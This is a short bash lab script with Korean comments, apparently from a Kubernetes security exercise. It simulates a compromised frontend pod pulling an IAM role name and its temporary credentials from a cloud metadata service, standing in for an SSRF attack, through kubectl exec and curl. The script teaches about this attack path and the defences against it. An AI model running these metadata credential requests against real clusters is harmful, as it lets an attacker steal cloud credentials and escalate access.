#!/usr/bin/env bash
# 실습 8: 뚫린 frontend(intruder)에서 클라우드 메타데이터 서비스로 자격 증명을 빼내 본다.
# 실제 공격은 frontend의 SSRF 취약점을 통해 공격자가 메타데이터 URL을 불러오게 한다.
# 여기서는 그 결과(파드에서 169.254.169.254 역할 서비스로 가는 요청)를 직접 재현한다.
P=/latest/meta-data/iam/security-credentials
echo "[intruder] 역할 이름:"
kubectl -n shop exec intruder -- sh -c "curl -s -m 3 http://metadata$P/" 2>/dev/null
echo "[intruder] 임시 자격 증명:"
kubectl -n shop exec intruder -- sh -c "curl -s -m 3 http://metadata$P/shop-node-role" 2>/dev/null
echo
